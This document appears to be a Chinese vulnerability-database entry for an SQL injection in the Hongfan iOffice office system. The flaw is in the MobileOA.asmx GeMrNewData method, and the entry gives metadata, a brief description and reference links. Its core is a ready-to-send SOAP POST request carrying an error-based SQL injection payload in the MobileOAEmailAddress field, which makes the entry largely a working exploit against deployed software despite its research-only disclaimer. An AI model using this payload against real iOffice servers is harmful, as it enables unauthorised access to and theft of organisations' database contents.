---
title: 红帆 IOffice /iOffice/prg/set/wss/MobileOA.asmx SQL 注入漏洞
cve: ''
severity: 严重
type: SQL注入,HW-2025
vendor: 红帆
product: 红帆IOffice
published: '2025-07-11'
poc: Public
language: http
source: https://gobysec.net/updates#Hongfan
biupoc_url: https://poc.biu.life/ti/UTu7Z3cp164pLVie-8n-dHaXx9lrlQ6H0Okud5UvuTcG-x2-HcHOk6n5mUvvCtwwMglk5VJchzwTS0PgE7Hmjl6a9TxPPHHeQJ6Kxo9yh8NuHftsgnV5
references:
- https://nosec.org/m/share/5894.html
- https://cn-sec.com/archives/4294684.html
- https://github.com/kk12-30/2025hvv
- https://cn-sec.com/archives/2545206.html
- https://blog.csdn.net/2301_80127209/article/details/139833424
---

# 红帆 IOffice /iOffice/prg/set/wss/MobileOA.asmx SQL 注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/UTu7Z3cp164pLVie-8n-dHaXx9lrlQ6H0Okud5UvuTcG-x2-HcHOk6n5mUvvCtwwMglk5VJchzwTS0PgE7Hmjl6a9TxPPHHeQJ6Kxo9yh8NuHftsgnV5) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：SQL注入,HW-2025
- **影响产品**：红帆IOffice
- **收录日期**：2025-07-11
- **PoC 状态**：Public

## 描述

红帆 IOffice 是一款企业办公自动化系统。该漏洞存在于 /iOffice/prg/set/wss/MobileOA.asmx 接口的 GeMrNewData 方法中，攻击者可以通过构造恶意的 SQL 语句注入参数 MobileOAEmailAddress，从而获取数据库中的敏感信息或执行其他恶意操作。

## PoC

```http
POST /iOffice/prg/set/wss/MobileOA.asmx HTTP/1.1
Content-Type: text/xml; charset=utf-8
Host: 

<?xml version="1.0" encoding="utf-8"?>
<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance"
               xmlns:xsd="http://www.w3.org/2001/XMLSchema"
               xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">
  <soap:Body>
    <GeMrNewData xmlns="http://tempuri.org/">
      <MobileOAEmailAddress>' AND 5079 IN (SELECT (CHAR(113)+CHAR(122)+CHAR(98)+CHAR(113)+(SELECT (CASE WHEN (5079=5079) THEN CHAR(49) ELSE CHAR(48) END))+CHAR(113)+CHAR(106)+CHAR(112)+CHAR(98)+CHAR(113)))-- eqJq</MobileOAEmailAddress>
    </GeMrNewData>
  </soap:Body>
</soap:Envelope>
```

独立文件：[`pocs/2025/2025_红帆-ioffice-ioffice-prg-set-wss-mobileoa-asmx-sql-注入漏洞.http`](../../pocs/2025/2025_红帆-ioffice-ioffice-prg-set-wss-mobileoa-asmx-sql-注入漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Hongfan
- https://nosec.org/m/share/5894.html
- https://cn-sec.com/archives/4294684.html
- https://github.com/kk12-30/2025hvv
- https://cn-sec.com/archives/2545206.html
- https://blog.csdn.net/2301_80127209/article/details/139833424
